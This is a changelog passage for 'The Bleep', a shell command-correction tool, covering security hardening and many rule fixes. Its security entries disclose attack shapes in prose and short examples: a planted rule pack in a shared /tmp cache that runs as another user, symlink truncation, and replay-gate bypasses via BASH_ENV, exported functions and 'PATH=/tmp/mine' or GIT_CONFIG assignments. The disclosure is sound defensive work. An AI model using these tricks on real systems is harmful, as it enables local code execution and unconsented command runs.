  before their contents are handed to the marshal parser.

- **Failure history is bounded and terminal-safe.** Oversized records are not
  stored or loaded, and `--pick` escapes control characters and line breaks
  before displaying commands and paths.

- **Learned corrections are written privately.** The local learning store is
  created with mode `0600` and its temporary file cannot follow a symlink on
  platforms that support `O_NOFOLLOW`.

- **Cache files are written and read privately.** The compiled rule pack and
  other local caches now use exclusive `0600` temporary files and refuse
  symlinked cache paths where the platform supports `O_NOFOLLOW`.

- **Learned state is read privately.** Learned corrections now refuse symlinked
  state files where the platform supports `O_NOFOLLOW`, matching their secure
  writer.

### Fixed

- **Pane capture ends the output at the right prompt.** The tmux, kitty,
  WezTerm and Zellij readers looked for a bare prompt after the failed
  command, but the capture is taken while `bleep` itself is running, so the
  line there is the prompt with `bleep` typed on it, and they never answered
  in the real shape. Zellij was also asked with a `--pane-id` flag its
  `dump-screen` does not have; it now dumps to a file.

- **A substitution inside quotes keeps the rest of its word.** In
  `echo "a $(b) c" && git st` the ` c"` after the substitution was dropped,
  leaving the first segment ending in an unbalanced quote.

- **A rule file that will not compile is reported.** With the rule pack on,
  the default, such a file in `~/.config/thebleep/rules` vanished with a debug
  line; the loader's warning now prints either way.

- **`--doctor` redirected to a file carries no colour escapes.** Colour now
  follows the stream being written to, not only stderr.

- **Rules that raised where they should abstain.** `brew_cask_dependency`
  quoted its `&&` chain and asked brew to install a cask by that name;
  `gulp_not_task` and `git_push_without_commits` could not match hyphenated
  names; `git_pull_uncommitted_changes` dropped the user's arguments;
  `git_dubious_ownership` quoted a path git had already quoted;
  `ln_no_hard_link` and `ag_literal` never matched after a replay;
  `sed_unterminated_s` re-quoted the whole line and made `> out` an argument;
  `not_on_path` lost the quoting in front of the program;
  `port_already_in_use` could aim `kill` at a client of the port rather than
  its listener; `touch`, `open`, `mercurial`, `javac`, `python_execute`,
  `pacman_not_found`, `rails_migrations_pending`, `wrong_hyphen_before_subcommand`
  and a dozen others now return nothing on odd output instead of raising.

- **The warm server answers for the client's directory**, and treats a
  question it cannot read as an error the client falls back from, not as
  "no correction".

- **Smaller ones.** Capital H and P are letters on Windows, not arrows; a
  startup file with non-ASCII in it no longer raises when the alias is
  configured for you; `--json` survives a removed working directory;
  `--alias` refuses a name with a trailing newline; the test suite keeps out
  of the real `~/.cache` and `~/.config`; `release.py` works from any
  directory; `install.sh --help` works when piped and the script survives an
  unset `HOME`.

- **Capture backend status now has one source of truth.** Runtime selection and
  `--doctor` use the same configured/available predicates, and explicit false
  test overrides no longer probe the host for a shell logger.

- **Inline and structured correction now abstain on incomplete shell syntax.**
  Unclosed quotes, substitutions and escapes are preserved instead of being
  handed to rules that could mistake their contents for command words.

- **`--why` now understands POSIX tool output on Windows.** Git for Windows
  can report `/usr/bin/mkdir: ... No such file or directory`; Bleep now parses
  that wording while still offering a safe PowerShell inspection command.

- **The compatibility lab now includes openSUSE Tumbleweed.** It installs the
  runner's current Python tooling and captures real `zypper` output alongside
  the existing GNU, BusyBox, slim, macOS and Windows probes. The artifact keeps
  helper-dependent rules explicit, and the zypper rule is now checked with its
  bounded live help output.

- **`sed` follows current GNU wording.** The correction now recognises the
  single-quoted `unterminated 's' command` emitted by current GNU sed as well
  as the older backtick form.

- **`mkdir` missed absolute executable paths in current runner output.** GNU
  coreutils can report `/usr/bin/mkdir: ...` when invoked by an inventory or
  wrapper; the correction now recognises that prefix without treating an
  unrelated `rmdir` failure as its own.

- **Compound corrections no longer edit an earlier command by accident.**
  Output-derived replacements now use the source-preserving command model and
  abstain when the reported word appears in more than one command, instead of
  replacing the first textual match.

- **`--why` now recognises DNS resolution failures.** A captured curl error
  such as `Could not resolve host: example.invalid` is explained with the
  hostname and a quoted, read-only lookup for the current platform.

- **`--why` suggested Linux-only checks on Windows.** Deterministic follow-up
  commands now match the target platform, including PowerShell clock and
  filesystem checks and a Windows-compatible port lookup.

- **A disappearing command could crash correction.** If an executable vanished
  between the safe lookup and the replay launch, The Bleep now treats that as
  unavailable output and continues without a traceback.

- **A program's colour hid its message from every rule that reads one.** Rules
  read output as text, and nothing took the terminal control sequences out
  first. deno is a clap program, so `clap_suggestion` -- which corrects any
  clap tool from clap's own wording, without knowing the tool's name -- should
  have covered it from the day it was written. What arrived was

  ```
  \x1b[0m\x1b[1m\x1b[31merror\x1b[0m: unrecognized subcommand 'runn'
  ```

  with a reset sequence between `error` and its colon, so the rule looking for
  `error: unrecognized subcommand` found nothing and `deno runn` had no
  correction while `ruff chekc` had one. deno honours `NO_COLOR` but never asks
  whether anything is watching, so that is what a rule got every time.

  Output now comes through `utils.without_control_sequences` on its way out of
  whichever reader produced it -- one place, so no reader and no rule needs to
  know. `\r`, `\n` and `\t` are left alone: they are the shape of the text, not
  decoration, and rules split on them.

- **`thebleep --version` printed a warning at people whose shell it did not
  recognise.** 4.0.3 added a word when a shell's version probe answers nothing,
  because for a real shell that means one that is not there or will not start.
  `Generic` is the driver for a shell nothing recognised: it has no program to
  ask and no version to fail to get, so it answered nothing by design and got
  complained at for it.

  ```
  $ thebleep --version
  [WARN] Could not determine Generic Shell version
  The Bleep 4.0.3 using Python 3.12.13 and Generic Shell
  ```

  Nothing had failed, and `--doctor` already reports an unrecognised shell as a
  problem, with advice, which is where that belongs. Corrections were never
  affected. `Generic._get_version` now answers `None` -- "there is no version to
  ask for" -- which is a different thing from a real driver's empty answer, and
  `tests/shells/test_generic.py` holds every driver to saying nothing when it has
  nothing to complain about.

## 4.0.3 — 2026-08-21

### Security

- **Exit status 127 authorised running your command again.** 126 and 127 are
  what a shell reports for `cannot execute` and `command not found`, and this
  read them as proof that nothing had happened -- so the previous command could
  be run a second time without asking. They are a *convention* the shell follows
  for its own failures, and nothing stops a program from exiting with either.
  The ones that do are exactly the ones that had already done something:

  ```bash
  $ make install                # a recipe's command was missing, four recipes
  make: cc: No such file        # having already run
  make: *** [install] Error 127
  $ bleep
  make install                  # run again, unasked
  ```

  `npm run`, `sh -c` and anything else that reports its child's status do the
  same. The shortcut is gone; the `PATH` lookup beside it was always the sound
  version of the same idea, and [Safe by
  default](README.md#safe-by-default) still describes the three cases that skip
  the question.
- **An empty `PATH` entry made a local program look absent.** `PATH=:/usr/bin`
  searches the current directory first -- that is what an empty component means
  on POSIX, and `shutil.which` honours it. This skipped it, and the replay gate
  reads "not on `PATH`" as "there is nothing there to run, so running it again
  is free". So a `./deploy` the shell had just found and run was run a second
  time without being asked about. `tests/test_utils.py` now holds the lookup to
  agreeing with `shutil.which` across five `PATH` shapes.
- **The cache directory in `/tmp` could run somebody else's code as you.** With
  no home directory to expand `~` against -- a service account, a cron job, a
  stripped container -- caches fell back to
  `/tmp/thebleep-cache-<user>`, created with whatever the umask allowed and
  never checked. What goes in there is the compiled rule pack, which the next
  correction `marshal.loads`es and `exec`s, and the filename is worked out from
  two public constants. So whoever created that directory first, with a pack of
  their own in it, ran code as you. It is created `0700` now, and one that
  exists and belongs to somebody else is refused rather than used.
- **The first-run tracker was a predictable name in a shared `/tmp`**, opened
  `'w'` -- so a symlink planted there beforehand was followed and whatever it
  pointed at was truncated. It lives under your own cache directory now, opened
  with `O_NOFOLLOW` and mode `0600`, which is what its sibling in the instant
  logger had always done.
- **Debug output named the values of your `env` setting**, which is where people
  keep tokens -- and `.github/ISSUE_TEMPLATE.md` asks for debug output to be
  pasted into a bug report. Both places that printed it log the names only now:
  the environment a replayed command is given, and the settings dump at the top
  of every `--debug` run. The template also says to read what you paste --
  `--doctor` is the output written to be safe to paste, and debug output is a
  copy of what happened and cannot be.
- **Every GitHub Action is pinned to a commit**, the publishing one especially:
  its job holds `id-token: write`, and a tag can be moved. `build` and `twine`
  are pinned too, so two builds of the same tag use the same toolchain.

### Added

- **A clone runs itself, with nothing installed.** The alias is shell code that
  calls The Bleep again, and it called it by the one name an installed copy has:
  `thebleep`, whatever that turns out to be on your `PATH`. A checkout had no
  way to say otherwise, so `python -m thebleep --alias` from a clone printed an
  alias pointing at the release you installed months ago -- you could work on
  4.0.3 all day and have 4.0.0 correcting your commands, with nothing anywhere
  to tell you. That is not a thing an installer should have to fix.

  Run it as the package and the alias names the interpreter and the checkout it
  came from, so the clone is the whole installation:

  ```bash
  eval "$(python3 ~/src/thebleep/thebleep/__main__.py --alias-loader)"
  ```

  One line in a startup file, works from any directory, no `PYTHONPATH`, and
  `git pull` is the upgrade. The interpreter named there needs `psutil` and
  `pyte`, which is the whole of the setup. `thebleep --alias` still says `thebleep`, so
  nothing about an installed copy changed. `THEBLEEP_COMMAND` overrides what
  goes into the alias, for a wrapper of your own or a shell whose quoting is not
  the quoting used here. `python -m thebleep` against a copy in `site-packages`
  keeps the ordinary answer -- there is no clone there to prefer.
- **`install.sh --dev`** installs a checkout *editable*, with whichever of `uv`,
  `pipx` or `pip` it finds, for when you would rather have `thebleep` on your
  `PATH` for real. Installing a checkout without it copies the files once, and
  the copy is stale by the next commit.

- **It corrects tools it has never heard of.** Until now the model was one rule
  per program, written after somebody noticed the program existed, and then left
  to rot when its wording changed -- seven such rules were found dead in a single
  afternoon. But the tools do not each invent their own way of saying it. They
  use a handful of argument parsers, and those print what they think you meant in
  shapes that do not vary:

  ```
  ruff chekc .          error: unrecognized subcommand 'chekc'
                          tip: a similar subcommand exists: 'check'

  gh reop list          unknown command "reop" for "gh"
                        Did you mean this?  repo

  black --chekc .       Error: No such option '--chekc'. (Did you mean one of:
                        '--check', ...)
  ```

  So there are now three rules that read the *parser* rather than the program --
  `clap_suggestion` for Rust tools, `cobra_suggestion` for Go tools and
  `click_suggestion` for Python ones -- and every program built with one is
  corrected without a line being written for it. `ruff`, `gh`, `helm` and `black`
  have no rules of their own and all four are corrected; so will whatever is
  released next year.

  Each is gated on a literal from its parser's wording, so the rule pack skips
  all three for a correction that cannot involve them.

  Three hand-written rules retire into them -- `cargo_no_command`,
  `uv_unknown_subcommand` and `kubectl_unknown_command` -- so the count is
  unchanged at 176 while the coverage is not. Their cases were added to the new
  rules' tests before the old rules were deleted, and one bug went with them:
  `cargo_no_command` took the mistyped word from the second position on the
  command line rather than from cargo's message, so `cargo --offline instal`
  was beyond it.
- **Mistyped options are corrected, not just subcommands** -- and for every
  program, not only the ones with a parser this recognises. `ls --colour`
  becomes `ls --color`, `git status --shrot` becomes `git status --short`,
  `tar --extrat` becomes `tar --extract`, `curl --verbse` becomes
  `curl --verbose`, `du --humn-readable` becomes `du --human-readable`,
  `ruff check --fixx` becomes `ruff check --fix`.

  Nothing did any of this before. The only rule that fired on a mistyped flag
  was `long_form_help`, which answered `ls --help` -- a help screen dressed as a
  correction, with the rest of your command discarded.

  `option_typo` reads the options out of the program's own usage when it printed
  them, which is what git does, so nothing is run. When the program printed only
  an invitation -- `Try 'ls --help' for more information.` -- it accepts the
  invitation and reads that. Without one, nothing is run: taking a program up on
  its own suggestion is a different thing from assuming some unknown program's
  `--help` is harmless. `long_form_help` still answers when there is no option
  close enough to offer, so `ls --zzzzzzqqq` is unchanged.

### Changed

- **`utils.replace_value`** replaces an option's value whether it was written
  `--sort name` or `--sort=name`. `replace_argument` looks for a whitespace-
  delimited word and cannot see the second, so it handed the script back
  unchanged and the suggestion was dropped as identical to the command -- two
  rules had each grown their own copy of the workaround.
- **A command is replayed in the shell it failed in.** Running it again went
  through `Popen(shell=True)`, which is the *platform's* shell -- `/bin/sh`, dash
  on Debian and Ubuntu -- whatever shell you had typed it in. So a bash-ism came
  back as an `sh` error and the correction was for a problem you never had:

  ```bash
  $ [[ -f /nope ]]                # bash: exits 1, prints nothing
  $ bleep
  /bin/sh: 1: [[: not found       # a different error entirely
  ```

  fish and zsh syntax the same, and PowerShell through `cmd.exe` is a total
  mismatch. Each shell now says how to run one of its own command lines. A POSIX
  shell on Windows is Git Bash or WSL, with its own `PATH` and its own
  `/usr/bin`, so there the replay stays on the platform's shell -- starting the
  other one reproduces a different machine.
- **`no_command` costs half what it did.** An unknown command is the commonest
  way a command fails, and this scanned every name on `PATH` twice -- once to
  decide whether to fire, once to work out the answer -- then made a third pass
  recomputing distances the second one had just produced. 187ms to 93ms across
  five typos on the machine in `bench/results`.
- **A huge shell history is read from the end.** `no_command` asks for history
  to break a tie on what you have actually run, and the whole file was read and
  decoded to look at the last ten entries. 34ms to 3.7ms on a 12MB history.
- **Twenty rules that never look at the output say so.** `requires_output`
  defaults to true, so each was switched off whenever the output was
  unavailable -- which is every correction where re-running your command was
  declined, and exactly when a rule that needs only the command is the one thing
  that could have helped.
- **A quarter of the word means a quarter.** `matching.max_distance` said
  "roughly a quarter" and then allowed 3 edits for anything longer than eight
  characters, which for a nine-letter word is a third: in a container with no
  systemd, `systemctl statu ssh` was answered with `sysctl statu ssh`.
- **The transport is scrubbed by name, not by `TB_` prefix.** Your own
  `TB_ANYTHING` reached the replayed command again; `TB_` is short enough to
  belong to a build system or an in-house tool, and deleting a stranger's
  variable makes the command behave differently the second time for a reason
  nobody could find.
- **<kbd>ctrl+p</kbd> goes back and <kbd>ctrl+n</kbd> goes forward**, which is
  what they do in every shell's own history. They were the other way round.
- **The hit rate in the README is reproducible.** It was measuring the machine:
  `apt_get` asks Debian's `command-not-found` database what provides `sl`, so the
  commit that recorded 80/80 scores 76/80 on a machine that has that database,
  with no code in between. The benchmark hides it, and the recording is now
  tracked so CI checks the README against it rather than skipping.
- **`whomi` no longer suggests `which`.** The question the whole tool exists to
  answer -- what did you mean -- had no module and no test. It was three utility
  functions inherited unexamined from The Fuck, and underneath them
  `difflib.SequenceMatcher`, which measures how similar two sequences are and
  was being asked how someone mistypes. Those are not the same thing:

      difflib ratio    gti/git 0.667    gti/tic 0.667    gti/gtk 0.667

  A four-way tie, decided by whichever order `PATH` happened to be read in --
  which is how `gti status` came to suggest `tic status`, the terminfo compiler.
  `git` earned no credit for being one *swap* away, because a common-subsequence
  measure has no idea what a transposition is.

  There is now a `thebleep.matching` module that owns the question, built on
  Damerau-Levenshtein distance, where a transposition costs one edit. The same
  comparison becomes `git` 1, `tic` 2, and the tie is gone. Anything further away
  than roughly a quarter of the word is not offered at all, which is what stops
  `wgte` reaching `getent` and `ping` reaching `pinky` -- a confident wrong
  answer being worse than none.

  Two further faults in the same path:

  - **Your history was an override rather than a hint.** The nearest name from
    your shell history went first with no comparison against the best answer
    available. `whoami` is one edit from `whomi`; `which` is three, and won
    because it was in the history -- put there by somebody running `which bleep`
    while debugging this very tool. The idea is worth keeping, so it now breaks
    a tie: a name you have used wins when it is *as good* a match, never when it
    is worse.
  - **Shell builtins were not candidates at all.** Only `PATH` was searched, so
    `exti` could not reach `exit`, nor `cdd` reach `cd`, however obvious the
    slip.

  `pip nistall` is now decided by the same measure rather than by the margin
  between two `difflib` ratios, so the destructive-subcommand list and the tuning
  constant added earlier in this release are both gone: a transposition of
  `install` is one edit away and `uninstall` is two, in both directions.
- **`tests/corpus/`, and the reason it exists.** There were 3,713 tests and not
  one asked *"given this typo, is the first suggestion sane?"* Every rule was
  checked on its own against a hand-written fixture of its own tool's output,
  which cannot catch what a user meets -- the answer they see comes out of the
  shared matching helpers and the ordering across rules, and no rule owns
  either. That is how the suite stayed green while `whomi` suggested `which`.

  The corpus is ~80 real typos and the answer each should get first, with a real
  `PATH` listing and a fixed history so it gives one answer on every machine and
  on Windows. It runs with the suite, so a regression in suggestion quality now
  fails the build.

### Fixed

- **A safety proof about the command, authorising something larger than the
  command.** Three holes, all of the same shape, all reported by a third-party
  review and reproduced end to end before being fixed. `is_inert()` says
  "running this again cannot have an effect"; what actually runs is *a shell, its
  startup files, an inherited environment, and then the command*.

  - **An exported shell function.** The replay runs `bash -c <script>` in the
    shell the command was typed in, and bash imports functions from its
    environment -- so `which('deploy')` returning `None` stopped meaning there
    was nothing to run. A function that appended to a file and failed appended
    twice, unasked. It is asked about now; the function is deliberately *not*
    stripped from the replay environment, because the interactive shell had it
    and running it is what reproduces the failure faithfully.
  - **`BASH_ENV`.** A non-interactive bash sources whatever it names before the
    command it was given, so replaying a command that did not exist *at all*
    still had an effect. Opening the shell was the effect.
  - **An assignment in front of the command.** `PATH=/tmp/mine git satus` had
    the dispatcher probe asking `/usr/bin/git` whether it has a `satus`, and
    using the answer to authorise re-running `/tmp/mine/git`, which is a
    different program with different subcommands and a side effect.
    `GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.deploy ... git deploy` is the
    same shape without swapping anything: those variables make `git --list-cmds`
    list `deploy`, and the probe runs without them. Any assignment in front of a
    command now costs a question -- the alternative is keeping a list of the
    variables that can change how a program resolves or behaves, which is
    exactly the sort of supposedly-complete list this module refuses to keep.
- **`xxd` is not read-only.** It takes an output file as its second operand, and
  `xxd -r patch.hex target` patches a file in place, which is what its own manual
  page demonstrates. It was on the list of commands that only ever read.
- **A path is not the program its name usually means.** `READ_ONLY` is a
  judgement about the program conventionally called `ls`; `./ls` is a file the
  user has specifically said to execute, and its name says nothing about what it
  does. One written for the occasion re-ran itself and doubled its side effect.
  A path costs a question now, `/bin/ls` included -- there is no test that tells
  `/bin/ls` from `./ls` without trusting the thing in question.
- **The helper output cap bounded nothing.** `tool_lines` sliced to 4MB *after*
  `communicate()` had already accumulated everything, so a helper that printed
  two gigabytes had already cost two gigabytes. It reads into the same bounded
  tail the replay uses; 100MB through the pipe now costs 256KB of peak memory.
- **Six more programs started without a timeout**, four named by the review and
  two found by the test written to refuse the next one: `git_branch_delete_checked_out`,
  `specific/archlinux`, `specific/brew`, `option_typo`, `git_hook_bypass` and
  `pip_unknown_command`. `tests/test_every_rule.py` now fails the build if
  anything under `thebleep/rules` or `thebleep/specific` calls `Popen`,
  `check_output`, `check_call` or `subprocess.run` directly.
- **`git commit` that *failed* was answered with `git reset HEAD~`.** The rule
  fired on any failed command containing `commit`, and every failed commit is a
  commit that has not happened -- so what it offered to throw away was the one
  before it. A failed hook, unmerged files or a stale index lock each left the
  previous commit one keystroke from gone. It now wants the commit to have
  worked, which is the moment it exists for.
- **`ln -s /etc/hostname /tmp/link` offered a symlink on top of
  `/etc/hostname`.** The rule moved the first argument that exists on disk to
  the end; when both exist that is the source. The command was written correctly
  and only wanted `-f`.
- **Twenty rules could hang for as long as the program they asked did.** `lsof`
  against a wedged NFS mount, `docker` against a dead daemon, `gradle` waiting
  on a daemon of its own -- none of them had a timeout, and a rule that raises
  is caught while a rule that never returns is The Bleep frozen at your prompt.
  Several also piped stderr and read only stdout, which deadlocks on a program
  chatty enough to fill that pipe. One helper now, with the timeout, the size
  cap and the `/dev/null` stderr in it -- and `fish -ic` and `tcsh -ic`, which
  read your config and run on the hot path of every correction in those shells,
  go through it too.
- **Replay output had no ceiling.** The timeout bounds how long a command has to
  print, not how much: a failed build can put hundreds of megabytes through the
  pipe in three seconds, and all of it was held in memory and then decoded into a
  second copy. The last 8MB is kept.
- **`THEBLEEP_REPEAT=false` turned repeat mode on.** It was missing from the list
  of settings read as booleans, so the string `false` was stored, and any
  non-empty string is true. The booleans are read off the defaults now, so one
  added later cannot be forgotten.
- **Nowhere to write a config was fatal.** `XDG_CONFIG_HOME` pointing at a file,
  a read-only home, a container mount: creating the config directory happened
  outside the error handling, so it was a traceback out of the middle of every
  correction and every `--alias` -- which is a shell that cannot start. Defaults
  are a complete answer; writing them down is a convenience.
- **A stale shell-logger socket ended every correction.** A daemon that exited
  and left its socket file behind gave `ConnectionRefusedError`; one that
  accepted and said nothing blocked forever. It is a reader like the others now:
  no answer means fall through to the next one. It also stopped at the first
  non-matching command, so correcting anything but the newest logged one
  silently switched off every rule that needs output.
- **A recording shorter than 1MB killed instant mode**, or the process: an empty
  file raised an uncaught `ValueError` and a partially written one raised
  `SIGBUS`. As much of it as there is, is mapped.
- **`--shell-logger` was unreachable through the alias.** The alias exports
  `TB_HISTORY`, and the correction branch was tested first -- so from any shell
  with the alias loaded, `bleep --shell-logger session.log` ran a correction
  instead, and with `require_confirmation` off it *executed* one.
- **A checkout at a path with a space produced a broken alias**, silently, for
  every POSIX shell: the quoting around the path closed the single-quoted alias
  body early. POSIX can spell an embedded quote, so it now does. tcsh cannot, so
  tcsh keeps its warning and its fallback.
- **`grep '??' notes` was not the command any rule saw.** `split_command` used
  `??` as its stand-in for an escaped space while `shlex` did the splitting, and
  `??` is two characters anybody can type.
- **A rule that returns something that is not a command costs that rule.** A
  custom rule with a path through it that returns `None` -- a regex that matched
  in `match` and did not here, the commonest mistake there is -- reached the
  display as `None.strip()` and took the whole CLI with it.
- **<kbd>ctrl+c</kbd> at a prompt on Windows raised a traceback.**
  `msvcrt.getwch` is documented to raise `KeyboardInterrupt`, which nothing
  caught. It aborts, the way it does on POSIX.
- **A process that exits while its tree is being killed is not an error.** Only
  `AccessDenied` was caught, so the ordinary way a timeout comes apart produced
  a traceback instead of "no output".
- **`FOO=1 gradle build` got the three-second timeout.** `slow_commands` was
  matched against the first word, and the command was two lines above; `sudo
  gradle`, `nice gradle` and `/usr/bin/gradle` missed it too. So the setting
  that exists to give a slow command longer gave it nothing, and it timed out
  with no output to correct from.
- **The shell-logger session reported success when it failed.** `waitpid`
  returns an encoded status, so a child that exited 1 gave 256, and
  `sys.exit(256)` exits *zero*.
- **`ls --sort=nmae` was answered with `ls --help`.** GNU prints the value it
  refused and every value it accepts; the last line of that was matched, the
  rest of the command thrown away, and a help screen offered as a correction.
- **`mkdir -p x && rmdir y` was answered with `mkdir -p -p x && rmdir y`.** `No
  such file or directory` is a message half the tools on the machine print, and
  the `mkdir` in that command had worked.
- **`ls-la` was answered with `lsblk`, and `gitstatus` with `aa-status`** -- with
  `ls -la` and `git status` one row below, behind an answer nobody would want. A
  missing space is one edit, and it was losing to three-edit neighbours.
- **`sudo apt-get updte` on a machine without sudo was answered with `su do
  apt-get updte`.** `su` is a prefix of `sudo`, so the rule split a real command
  name it had never heard of; `git k` for `gitk` and `pip x` for `pipx` are the
  same slip.
- **`diff --colour=alwys a b` was answered with `diff --color a b`**, silently
  dropping the value and suggesting a different command.
- **An option correction could be offered twice**, where a name reached the
  ranking from both the printed usage and `--help`.
- **`apt instal vim` gets a correction again.** apt 3.0 -- Debian trixie,
  Ubuntu 25.04 and newer -- prints `Error: Invalid operation instal` where
  apt-get prints `E: Invalid operation instal`, and only apt-get's wording was
  matched. So `apt-get instal vim` worked and `apt` -- the one everybody
  actually types -- got nothing at all.
- **`man nosuchpage` no longer suggests `nosuchpage --help`.** With no manual
  page the rule offered `<last argument> --help`, which is a good answer for
  `man ls` on a machine with no man pages and not a command at all for a name
  that does not exist. Shell builtins still count, so `man read` is still
  answered with `read --help`.
- **`ls -la` in an empty directory no longer suggests `ls -A -la`.** `ls_all`
  only checked that the output was empty, so a command that had already asked
  for hidden files was told to ask again.
- **Instant mode gave up on any command too long for the terminal.** A command
  wider than the screen is echoed across several rows, and the recording keeps
  those rows as separate lines -- so looking for every word of the command in
  *one* line found nothing, and instant mode fell back to asking whether it
  could re-run your command, which is the one thing it exists to avoid. At
  eighty columns that was every command over about seventy-five characters, and
  `pip install -r requirements-dev.txt --extra-index-url ...` is not an unusual
  thing to type. The rows are rejoined now, recognised by the terminal having
  filled one completely.
- **Instant mode no longer tracebacks on a command it cannot parse.** The
  reader called `shlex.split` unguarded, so an unbalanced quote -- or a `#`
  comment, which bash allows by default -- put a `ValueError` traceback on the
  screen in place of a correction. `rerun.py` has carried the guard for this
  since 4.0.0, with a comment saying why: an unbalanced quote is exactly the
  sort of thing somebody asks to have fixed. The other reader has it now too.
- **Three rules that fired on whatever the output happened to be.** Each one
  answered a command it had no business answering, and between them they covered
  every failing `git commit`, `git diff` and `git push`.
  - `git_hook_bypass` matched any `git am`, `commit` or `push` and did not even
    need to see what went wrong, so **declining to re-run your command was
    answered with `--no-verify`** -- it was the only rule left that could match.
    The suggestion is a lie (no hook ran, none failed) and it is the one with
    consequences: somebody who said "no, do not re-run my command" and then
    pressed enter had skipped their own pre-commit checks. It now needs the
    output, needs an executable hook for that subcommand to actually exist --
    wherever `core.hooksPath` puts them -- and sits after the rules that know
    what the error really was, because git prints nothing of its own when a hook
    fails and there is no marker to be sure of.
  - `git_commit_amend` matched `'commit' in script_parts` and nothing else, so a
    commit that failed inside an unresolved merge was answered with
    `git commit --amend` -- where `git add` is the answer -- and the typed
    message was thrown away. It now wants the commit to have *succeeded*, which
    is the moment it is actually for, and puts `--amend` into the command rather
    than replacing it, so `git commit -m "wip"` keeps its message.
  - `git_diff_staged` matched any `git diff` without `--staged`, so
    `git diff README.md --cached` -- which fails because the flag is in the
    wrong place -- was answered with `git diff --staged README.md --cached`,
    failing identically and leaving `git_flag_after_filename`, which gets it
    right, behind it. It too now wants the previous command to have succeeded,
    which is the case it is for: a `git diff` that printed nothing because
    everything is staged.
- **tcsh's `--alias-loader` has never worked, and now does.** It printed a stub
  that calls itself once it has replaced itself -- which is what a loader is
  everywhere else. tcsh expands an alias when it *parses* the line, so the
  self-reference was expanded before the `eval` meant to redefine it had run,
  and tcsh answered `Alias loop.` Every time, for as long as that line was in
  the `.cshrc`, and it was the documented way to install for tcsh.

  There is no way to write the stub that avoids it, because the loop *is* the
  self-reference and the self-reference is the point. So the flag gives tcsh the
  real alias, which works. What tcsh gives up is the loader's one advantage: the
  body goes into the startup file rather than being generated fresh, so after an
  upgrade that changes the body the line has to be regenerated.
- **Nushell can run the corrections it is given.** Three of the commonest --
  `cd` into a directory that does not exist, `touch` a file in one, `cp` into
  one -- all emitted `mkdir -p`, and Nushell's `mkdir` is its own command with
  no such flag: `The \`mkdir\` command doesn't have flag \`-p\``. The suggestion
  did not parse, and in the one shell where the user has to press return
  themselves, so they got to watch it fail. Nushell's `mkdir` creates parents
  unconditionally, so the flag simply goes. There is a test that no rule
  hard-codes it again.
- **Ctrl+C at the replay question no longer prints a traceback.** `get_key`
  returns a sentinel object rather than a string for Ctrl+C, Escape and the
  arrows, and the question called `.lower()` on it -- so the obvious way to say
  "no, leave it alone" answered with `AttributeError: '_GenConst' object has no
  attribute 'lower'`. The test for this handed it the *string* `'\x03'`, so it
  agreed with a contract the real function does not have; it uses the real
  values now.
- **The first correction in a shell no longer thinks your command worked.**
  Introduced by the exit-status check in this same release, and only through the
  loader -- which is the documented way to install, so it is the way most people
  would have met it. The stub is:

  ```bash
  bleep() {
      eval "$(TB_SHELL=bash thebleep --alias bleep)";
      bleep "$@";
  }
  ```

  That `eval` is a command of its own, so it replaces `$?` before the real alias
  -- whose first act is to read `$?` -- ever sees it. The status was therefore
  the `eval`'s zero, a command that had just failed looked like one that had
  succeeded, and `bleep` answered `No bleeps given`. The second time in the same
  shell it worked, because by then the stub had replaced itself. A failure that
  happens once per shell and never again is a maddening thing to report.

  The stub saves `$?` first and hands it over, and the alias prefers what it was
  handed. Reproduced in bash, zsh and fish through the loader, fixed in all
  three, and there is a test that the stub passes it on.
- **A command that worked is no longer run again.** Nothing consulted the exit
  status of the command being corrected, so `bleep` after a *success* offered to
  re-run it -- and then corrected whatever the second run happened to say. The
  clearest case: `git tag v9` succeeds silently; run it again and it says
  `already exists`; the suggestion was `git tag --force v9`, moving a tag that
  was already right, from output the user never saw. `git deploy` (an alias for
  a deploy script), `echo x >> log` and every other non-idempotent command were
  exposed the same way.

  The alias now hands over `$?` as its very first act, before reading the
  history or the alias list replaces it, and a command that exited 0 is not
  re-run and not asked about -- there is nothing to gain by asking. This is
  checked *after* the existing "can this have an effect" test, on purpose: `ls`
  that printed nothing also exited 0, and is still re-read and still offered
  `ls -A`.

  Two statuses go the other way. 127 (`command not found`) and 126 (`cannot
  execute`) mean the command never ran, so re-running it is certain to do
  nothing -- and the shell's own answer covers an alias, a shell function and a
  `PATH` that has changed since, none of which a name lookup sees.

  bash, zsh and fish report it. tcsh, Nushell and PowerShell do not yet, and
  there the behaviour is exactly what it was; so it is for anyone whose startup
  file still has an alias from an earlier release.
- **Answering the replay question `y` and then Enter no longer means "no".**
  A keypress was read as "up to six bytes, whatever is there", so a key with
  something behind it swallowed the lot: `y⏎` -- which is how everybody answers
  a `[y/N]` prompt -- arrived as `y\r`, and `y\r` is not `y`. The prompt that
  guards whether your previous command runs a second time was reading the
  opposite of the answer given, and saying `no` back while it did it. An arrow
  key with an Enter behind it was dropped the same way, with no redraw and
  nothing to show it had happened.

  A key is one byte now, and more only while the key is genuinely unfinished --
  an escape sequence, or a character outside ASCII. What is left in the buffer
  is not lost: the Enter after the `y` is read by the next prompt, which is
  where somebody typing `y⏎` wanted it to go. Confirmed through a real terminal
  in both directions.
- **`git branch -d master` no longer deletes `main`.** One keypress, a branch
  nobody had named, gone. Two faults stacked. `git_branch_delete_checked_out`
  matched `error: Cannot delete branch 'x' checked out at`, which is what git
  2.45 and older printed; 2.46 renamed it to `cannot delete branch 'x' used by
  worktree at`, so on any current git the rule went dead. With it dead
  `git_main_master` answered the error instead -- and that rule fired on any git
  output containing `'master'` and rewrote the command by plain string
  substitution, so the suggestion was `git branch -d main`.

  Both are fixed: the first accepts either wording, and the second now requires
  git to have said the name is one it does *not* have (`did not match any
  file(s)`, `branch 'x' not found`, `not something we can merge`, `invalid
  upstream`). An error about a branch that exists is no longer a reason to
  rename it, and the substitution is by word rather than by substring, so
  `release/master-fix` is left alone.
- **`cp a.txt dir/a.txt` no longer makes a *directory* called `a.txt`.**
  `cp_create_destination` ran `mkdir -p` on the whole destination, filename
  included, so the copy landed inside a directory named after the file it should
  have been -- and the command exited 0, so nothing said otherwise. It also
  fired when the missing thing was the *source*, where there is nothing to make:
  `mv typoo.txt newname.txt` suggested `mkdir -p newname.txt && mv ...`, which
  failed and left the directory behind. It now reads which path the message
  names -- `cannot create` and `cannot move ... to` name the destination,
  `cannot stat` names the source -- and makes the directory holding it. GNU and
  busybox wordings both captured; busybox `mv` is left alone because it says the
  same thing whichever path is missing.
- **`pip nistall requests` no longer offers only `pip uninstall requests`.**
